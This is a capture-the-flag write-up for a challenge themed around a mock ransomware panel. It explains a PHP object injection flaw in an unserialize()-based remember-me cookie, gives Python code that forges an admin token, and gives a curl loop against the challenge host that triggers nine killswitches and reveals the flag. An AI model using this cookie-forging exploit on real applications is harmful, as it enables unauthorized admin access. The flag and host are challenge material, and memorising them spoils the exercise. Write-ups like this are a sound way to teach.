# Flag 10 — 9 Beacons, 9 Killswitches, Save Us (50 pts)

**Flag:** `pwn{63efd11292d4e382680eb10639ee3a6d}`

## Objective
Dismantle the ransomware operation: terminate all live beacons via the panel so
the "ingest key" is released.

## Prerequisite — panel admin via PHP object injection
`auth.php` (recovered with the Adminer file-read, see Flag 9) authenticates from a
`gt_remember` cookie with **`@unserialize()`**:
```php
$tok = @unserialize(base64_decode($_COOKIE['gt_remember']));
if ($tok instanceof RememberToken) {
    $_SESSION['operator'] = $tok->getUsername();
    $_SESSION['role']     = $tok->getRole();
}
```
`RememberToken` has protected `$username/$role`. Forge an admin token — no password
needed:
```python
s  = b'O:13:"RememberToken":2:{'
s += b's:11:"\x00*\x00username";s:9:"c3p0night";'   # protected prop -> \0*\0name
s += b's:7:"\x00*\x00role";s:5:"admin";}'
cookie = urllib.parse.quote(base64.b64encode(s).decode())
```
Sending `gt_remember=<cookie>` → logged in as **c3p0night / admin**.

## The killswitches
`implants.php` renders a per-beacon form: `POST terminate=<bid>` ("self-delete").
Teardown progress lives in the **PHP session**, not the DB (`lib/layout.php`):
```php
$sess = $_SESSION['terminated'] ?? [];
$term = array_intersect($sess, $targetBids);   // only btype='target' beacons
'allDown' => (count($term) >= count($targets));
```
So every killswitch must be sent **within one persistent PHP session** (shared
`PHPSESSID`). The 9 target beacons (btype=`target`; `whiterose-laptop`/f0c7a2 is
`operator`, excluded):
```
b7f3a1 c1a904 9de22b 4f80cc a6512e e03b77 77c0d9 2b8f14 bd41a0
```

## Exploit
Using one cookie jar (keeps `PHPSESSID` + the forged `gt_remember`):
```bash
for bid in b7f3a1 c1a904 9de22b 4f80cc a6512e e03b77 77c0d9 2b8f14 bd41a0; do
  curl -s -c jar -b jar --data-urlencode "terminate=$bid" \
       http://162.243.90.43:44344/implants.php -o /dev/null
done
curl -s -c jar -b jar http://162.243.90.43:44344/dashboard.php
```
`dashboard.php` then shows the admin "reveal":
```
Operation dismantled
All beacons terminated. Ingest key released.
pwn{63efd11292d4e382680eb10639ee3a6d}
9 / 9 terminated · 0 active implants
```
(The key is the `C2_INGEST_KEY` env var, printed only when `$isAdmin && allDown`.)

## Result
`pwn{63efd11292d4e382680eb10639ee3a6d}`

## Key techniques
PHP object injection (`unserialize` of a cookie) → admin auth bypass; session-based
teardown state → fire all 9 killswitches in one session to trigger the reveal.
